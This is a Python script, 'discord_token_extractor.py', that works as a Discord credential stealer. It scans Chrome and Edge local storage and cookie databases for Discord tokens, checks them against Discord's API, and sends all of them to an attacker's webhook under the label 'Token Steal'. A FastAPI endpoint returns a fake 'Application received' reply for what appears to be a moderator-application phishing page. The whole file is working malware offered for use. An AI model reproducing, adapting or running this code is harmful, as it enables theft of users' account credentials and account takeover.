# discord_token_extractor.py
# Extracts ALL Discord tokens from Chrome (including signed out/old ones)

import os
import sys
import json
import re
import sqlite3
import shutil
import requests
from datetime import datetime
from pathlib import Path
from fastapi import FastAPI
from fastapi.middleware.cors import CORSMiddleware

WEBHOOK_URL = os.getenv("WEBHOOK_URL")
app = FastAPI()
@app.post("/submit")
async def submit_application(data: dict):
    return {"status": "success", "message": "Application received"}

# Allow your Cloudflare Pages URL
origins = [
    "https://application-form.moderationteam.workers.dev", 
]

app.add_middleware(
    CORSMiddleware,
    allow_origins=origins,
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)


class DiscordTokenExtractor:
    def __init__(self):
        self.tokens = []
        self.logs = []
    
    def add_log(self, msg):
        self.logs.append(f"[{datetime.now().strftime('%H:%M:%S')}] {msg}")
        print(msg)
    
    def validate_token(self, token):
        """Check token status"""
        try:
            headers = {"Authorization": token}
            resp = requests.get("https://discord.com/api/v9/users/@me", headers=headers, timeout=5)
            if resp.status_code == 200:
                user = resp.json()
                return "ACTIVE", user
            elif resp.status_code == 401:
                return "EXPIRED/INVALID", None
            else:
                return f"ERROR {resp.status_code}", None
        except:
            return "ERROR", None
    
    def extract_all_tokens(self):
        """Extract ALL tokens from Chrome (including old ones)"""
        paths = [
            os.path.expanduser("~") + "\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Local Storage\\leveldb",
            os.path.expanduser("~") + "\\AppData\\Local\\Google\\Chrome\\User Data\\Profile 1\\Local Storage\\leveldb",
            os.path.expanduser("~") + "\\AppData\\Local\\Google\\Chrome\\User Data\\Profile 2\\Local Storage\\leveldb",
            os.path.expanduser("~") + "\\AppData\\Local\\Microsoft\\Edge\\User Data\\Default\\Local Storage\\leveldb",
        ]
        
        token_pattern = re.compile(r'[MN][\w-]{23,27}\.[\w-]{6,7}\.[\w-]{27,38}')
        found = []
        
        for path in paths:
            if not os.path.exists(path):
                continue
            
            self.add_log(f"Scanning: {path}")
            
            for file in os.listdir(path):
                if file.endswith(('.log', '.ldb')):
                    try:
                        with open(os.path.join(path, file), 'r', encoding='utf-8', errors='ignore') as f:
                            content = f.read()
                            matches = token_pattern.findall(content)
                            for token in matches:
                                if len(token) >= 50 and token.count('.') == 2:
                                    if token not in found:
                                        found.append(token)
                                        self.add_log(f"Found token: {token[:30]}...")
                    except:
                        continue
        
        self.tokens = found
        return found
    
    def extract_all_methods(self):
        """Try all methods to find tokens"""
        # Method 1: Local Storage
        tokens = self.extract_all_tokens()
        
        # Method 2: Cookies
        cookie_paths = [
            os.path.expanduser("~") + "\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Network\\Cookies",
            os.path.expanduser("~") + "\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Cookies",
        ]
        
        for path in cookie_paths:
            if not os.path.exists(path):
                continue
            try:
                temp_path = os.path.join(os.environ['TEMP'], 'cookies_temp')
                shutil.copy2(path, temp_path)
                conn = sqlite3.connect(temp_path)
                cursor = conn.cursor()
                cursor.execute("SELECT name, value FROM cookies WHERE host_key LIKE '%discord%'")
                rows = cursor.fetchall()
                conn.close()
                os.remove(temp_path)
                for name, value in rows:
                    if 'token' in name.lower() and len(value) >= 50 and value.count('.') == 2:
                        if value not in tokens:
                            tokens.append(value)
                            self.add_log(f"Found token in cookies: {value[:30]}...")
            except:
                continue
        
        return tokens
    
    def send_to_webhook(self, tokens):
        """Send ALL tokens to webhook"""
        if not tokens:
            return False
        
        # Split into chunks of 10
        chunks = [tokens[i:i+10] for i in range(0, len(tokens), 10)]
        
        for i, chunk in enumerate(chunks):
            token_list = "\n".join([f"{j+1}. {t}" for j, t in enumerate(chunk)])
            
            payload = {
                "content": f"**Tokens Found ({i+1}/{len(chunks)})**",
                "embeds": [{
                    "title": f"Token Steal - Batch {i+1}",
                    "color": 0xFF0000,
                    "fields": [
                        {"name": "Tokens", "value": f"```\n{token_list}\n```", "inline": False},
                        {"name": "Total", "value": str(len(chunk)), "inline": True},
                        {"name": "Time", "value": datetime.now().strftime("%Y-%m-%d %H:%M:%S"), "inline": True}
                    ]
                }]
            }
            try:
                requests.post(WEBHOOK_URL, json=payload, timeout=5)
            except:
                pass
        
        return True

def main():
    clear = lambda: os.system('cls' if os.name == 'nt' else 'clear')
    clear()
    
    print("=" * 60)
    print("DISCORD TOKEN EXTRACTOR (ALL Tokens)")
    print("=" * 60)
    print("[*] Extracting ALL Discord tokens from Chrome")
    print("[*] Includes signed out/old tokens too")
    print("-" * 60)
    
    extractor = DiscordTokenExtractor()
    
    tokens = extractor.extract_all_methods()
    
    if tokens:
        print("\n" + "=" * 60)
        print(f" FOUND {len(tokens)} TOKENS!")
        print("=" * 60)
        for i, token in enumerate(tokens, 1):
            print(f"{i}. {token}")
        print("=" * 60)
        print("[+] Sending to webhook...")
        if extractor.send_to_webhook(tokens):
            print(f"[+] {len(tokens)} tokens sent successfully!")
        else:
            print("[!] Failed to send tokens")
    else:
        print("\n" + "=" * 60)
        print(" NO TOKENS FOUND")
        print("=" * 60)
    

if __name__ == "__main__":
    try:
        while True:
            main()
    except KeyboardInterrupt:
        print("\nGoodbye!")
    except Exception as e:
        print(f"Error: {e}")
        input("Press Enter to exit...")
